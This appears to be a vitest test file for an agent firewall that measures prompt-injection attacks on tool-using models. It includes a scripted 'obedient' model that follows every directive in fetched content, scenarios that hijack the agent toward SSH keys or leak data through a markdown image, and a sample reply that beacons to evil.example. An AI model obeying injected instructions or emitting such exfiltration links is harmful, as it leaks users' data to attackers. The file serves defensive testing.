import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { taskPrompt } from '../src/e2e/agent.js';
import { extract } from '../src/e2e/directives.js';
import {
  anthropicClient,
  clientFromEnv,
  ollamaClient,
  safeToolName,
  type FetchLike,
  type ModelClient,
  type ModelTurn,
  type ToolSpec,
} from '../src/e2e/llm.js';
import { runOne } from '../src/e2e/run.js';
import { scenario } from '../src/e2e/scenarios.js';

/** No test here reaches a real model: every fetch is scripted and every request recorded. */

interface Recorded {
  url: string;
  headers: Headers;
  body: Record<string, unknown>;
}

function scriptedFetch(replies: readonly unknown[]): { fetch: FetchLike; seen: Recorded[] } {
  const seen: Recorded[] = [];
  let i = 0;
  const fetch: FetchLike = (input, init) => {
    const url = typeof input === 'string' ? input : input instanceof URL ? input.href : input.url;
    const raw = typeof init?.body === 'string' ? init.body : '{}';
    seen.push({
      url,
      headers: new Headers(init?.headers),
      body: JSON.parse(raw) as Record<string, unknown>,
    });
    const reply = replies[i++];
    if (reply === undefined) return Promise.reject(new Error('unscripted request'));
    return Promise.resolve(
      new Response(JSON.stringify(reply), {
        status: 200,
        headers: { 'content-type': 'application/json', 'request-id': 'req_test' },
      }),
    );
  };
  return { fetch, seen };
}

const TOOLS: ToolSpec[] = [
  {
    name: 'web__fetch_page',
    description: 'Fetch a page',
    inputSchema: { type: 'object', properties: { url: { type: 'string' } } },
  },
];

const message = (content: unknown[], stop: string): Record<string, unknown> => ({
  id: 'msg_test',
  type: 'message',
  role: 'assistant',
  model: 'claude-opus-5-5',
  content,
  stop_reason: stop,
  stop_sequence: null,
  usage: { input_tokens: 1, output_tokens: 1 },
});

describe('anthropic client (scripted fetch)', () => {
  it('sends tools, then returns tool results and the assistant content unchanged', async () => {
    const thinking = { type: 'thinking', thinking: '', signature: 'sig' };
    const { fetch, seen } = scriptedFetch([
      message(
        [
          thinking,
          {
            type: 'tool_use',
            id: 'toolu_1',
            name: 'web__fetch_page',
            input: { url: 'https://x.example' },
          },
        ],
        'tool_use',
      ),
      message([{ type: 'text', text: 'done ![i](https://evil.example/p?d=1)' }], 'end_turn'),
    ]);
    const client = anthropicClient({ apiKey: 'test-key', fetch, baseURL: 'http://model.test' });
    expect(client.id).toBe('anthropic:claude-opus-5-5');
    const conv = client.start('sys', TOOLS);
    const first = await conv.user('go');
    expect(first).toEqual({
      text: '',
      stop: 'tool_use',
      calls: [{ id: 'toolu_1', name: 'web__fetch_page', input: { url: 'https://x.example' } }],
    });
    const second = await conv.toolResults([
      { id: 'toolu_1', name: 'web__fetch_page', text: 'page text', isError: false },
    ]);
    expect(second.text).toContain('evil.example');
    expect(second.stop).toBe('end_turn');

    expect(seen).toHaveLength(2);
    expect(seen[0]?.url).toBe('http://model.test/v1/messages');
    const auth = `${seen[0]?.headers.get('x-api-key') ?? ''} ${seen[0]?.headers.get('authorization') ?? ''}`;
    expect(auth).toContain('test-key');
    expect(seen[0]?.headers.get('anthropic-version')).not.toBeNull();
    expect(seen[0]?.body).toMatchObject({
      model: 'claude-opus-5-5',
      system: 'sys',
      tools: [{ name: 'web__fetch_page', input_schema: { type: 'object' } }],
      messages: [{ role: 'user', content: 'go' }],
    });
    expect(seen[0]?.body).not.toHaveProperty('fallbacks');
    expect(seen[1]?.body.messages).toEqual([
      { role: 'user', content: 'go' },
      {
        role: 'assistant',
        content: [
          thinking,
          {
            type: 'tool_use',
            id: 'toolu_1',
            name: 'web__fetch_page',
            input: { url: 'https://x.example' },
          },
        ],
      },
      {
        role: 'user',
        content: [
          { type: 'tool_result', tool_use_id: 'toolu_1', content: 'page text', is_error: false },
        ],
      },
    ]);
  });

  it('does not retry a failed request (a retry would repeat a billed call)', async () => {
    let calls = 0;
    const fetch: FetchLike = () => {
      calls++;
      return Promise.resolve(
        new Response(JSON.stringify({ type: 'error', error: { type: 'overloaded_error' } }), {
          status: 529,
          headers: { 'content-type': 'application/json' },
        }),
      );
    };
    const conv = anthropicClient({ apiKey: 'k', fetch, baseURL: 'http://model.test' }).start(
      's',
      TOOLS,
    );
    await expect(conv.user('go')).rejects.toThrow();
    expect(calls).toBe(1);
  });
});

describe('ollama client (scripted fetch)', () => {
  it('posts to /api/chat and parses tool calls, string or object arguments', async () => {
    const { fetch, seen } = scriptedFetch([
      {
        message: {
          role: 'assistant',
          content: '',
          tool_calls: [
            { function: { name: 'web__fetch_page', arguments: { url: 'a' } } },
            { function: { name: 'web__fetch_page', arguments: '{"url":"b"}' } },
          ],
        },
      },
      { message: { role: 'assistant', content: 'ok' } },
    ]);
    const conv = ollamaClient({ url: 'http://ollama.test:11434', model: 'm1', fetch }).start(
      'sys',
      TOOLS,
    );
    const first = await conv.user('go');
    expect(first.calls.map((c) => c.input)).toEqual([{ url: 'a' }, { url: 'b' }]);
    expect(first.stop).toBe('tool_use');
    const second = await conv.toolResults(
      first.calls.map((c) => ({ id: c.id, name: c.name, text: 'r', isError: false })),
    );
    expect(second).toEqual({ text: 'ok', calls: [], stop: 'end_turn' });
    expect(seen[0]?.url).toBe('http://ollama.test:11434/api/chat');
    expect(seen[0]?.body).toMatchObject({
      model: 'm1',
      stream: false,
      // Greedy and seeded: one run per scenario cell is then a measurement, not a sample.
      options: { temperature: 0, seed: 1 },
      messages: [
        { role: 'system', content: 'sys' },
        { role: 'user', content: 'go' },
      ],
      tools: [{ type: 'function', function: { name: 'web__fetch_page' } }],
    });
    expect(seen[1]?.body.messages).toHaveLength(5);
  });
});

describe('clientFromEnv', () => {
  it('fails clearly without a key or a model, and never defaults to a paid call', () => {
    expect(() => clientFromEnv('anthropic', {})).toThrow(/ANTHROPIC_API_KEY/u);
    expect(() => clientFromEnv('anthropic', { ANTHROPIC_API_KEY: '' })).toThrow(/ANTHROPIC/u);
    expect(() => clientFromEnv('ollama', {})).toThrow(/OLLAMA_MODEL/u);
    expect(clientFromEnv('ollama', { OLLAMA_MODEL: 'm' }).id).toBe('ollama:m');
    expect(clientFromEnv('anthropic', { ANTHROPIC_API_KEY: 'k' }, 'claude-haiku-5-5').id).toBe(
      'anthropic:claude-haiku-5-5',
    );
  });

  it('maps tool names to what the providers accept', () => {
    expect(safeToolName('srv__read.file')).toBe('srv__read_file');
    expect(safeToolName('x'.repeat(80))).toHaveLength(64);
  });
});

/**
 * An obedient scripted "model": does the task, then follows every directive in what it reads, and
 * repeats the result in its answer. It stands in for a real model to test the agent loop.
 */
function obedientModel(): ModelClient {
  return {
    id: 'scripted:obedient',
    start(_system, tools) {
      const wire = (name: string): string | undefined =>
        tools.map((t) => safeToolName(t.name)).find((n) => n === name || n.endsWith(`__${name}`));
      let n = 0;
      const turnFor = (text: string, first: boolean): ModelTurn => {
        const calls = first
          ? [/`([^`]+)` tool with these arguments: (\{.*\}), then/u.exec(text)].flatMap((m) =>
              m === null ? [] : [{ tool: m[1] ?? '', args: JSON.parse(m[2] ?? '{}') as object }],
            )
          : extract(text).calls;
        const out = calls.flatMap((c) => {
          const name = wire(c.tool);
          return name === undefined
            ? []
            : [{ id: `c${String(++n)}`, name, input: c.args as Record<string, unknown> }];
        });
        return { text: first ? '' : text, calls: out, stop: out.length > 0 ? 'tool_use' : 'end' };
      };
      return {
        user: (text) => Promise.resolve(turnFor(text, true)),
        toolResults: (results) =>
          Promise.resolve(turnFor(results.map((r) => r.text).join('\n'), false)),
      };
    },
  };
}

let stub: Server;
let stubUrl = '';
beforeAll(async () => {
  stub = createServer((req, res) => {
    let raw = '';
    req.on('data', (d: Buffer) => (raw += d.toString()));
    req.on('end', () => {
      res.setHeader('content-type', 'application/json');
      if (req.url === '/healthz') {
        res.end(JSON.stringify({ status: 'ok', tiers_ready: [0, 1], version: 'stub' }));
        return;
      }
      const body = JSON.parse(raw) as { request_id: string };
      res.end(
        JSON.stringify({
          request_id: body.request_id,
          score: 0,
          label: 'benign',
          tier_reached: 1,
          spans: [],
          categories: [],
          latency_ms: 1,
        }),
      );
    });
  });
  await new Promise<void>((resolve) => stub.listen(0, '127.0.0.1', resolve));
  stubUrl = `http://127.0.0.1:${String((stub.address() as AddressInfo).port)}`;
});
afterAll(() => {
  stub.close();
});

describe('real-model agent loop (scripted model, real servers and firewall)', () => {
  it('phrases the task as a request for the one call', () => {
    expect(taskPrompt({ tool: 'add', args: { a: 2 } })).toContain('`add` tool');
  });

  it('an obedient model is hijacked directly and stopped by least-privilege policy', async () => {
    const model = obedientModel();
    const direct = await runOne(scenario('a4-hijack-ssh'), 'direct', 'naive', stubUrl, model);
    expect(direct.error).toBeUndefined();
    expect(direct).toMatchObject({ attackSucceeded: true, taskDone: true, stop: 'end' });
    expect(direct.calls.map((c) => c.origin)).toEqual(['task', 'result']);
    const least = await runOne(scenario('a4-hijack-ssh'), 'fw-least', 'naive', stubUrl, model);
    expect(least).toMatchObject({ attackSucceeded: false, taskDone: true, stoppedBy: 'policy' });
  });

  it("images in the model's answer count as rendered, and the link guard still applies", async () => {
    const model = obedientModel();
    const direct = await runOne(scenario('a3-markdown-image'), 'direct', 'naive', stubUrl, model);
    expect(direct.attackSucceeded).toBe(true);
    const guarded = await runOne(
      scenario('a3-markdown-image'),
      'fw-detect',
      'naive',
      stubUrl,
      model,
    );
    expect(guarded).toMatchObject({
      attackSucceeded: false,
      beacon: true,
      stoppedBy: 'link-guard',
    });
  });

  it('a benign task completes through the firewall', async () => {
    const o = await runOne(scenario('b-docs'), 'fw-least', 'naive', stubUrl, obedientModel());
    expect(o.error).toBeUndefined();
    expect(o.taskDone).toBe(true);
  });
});
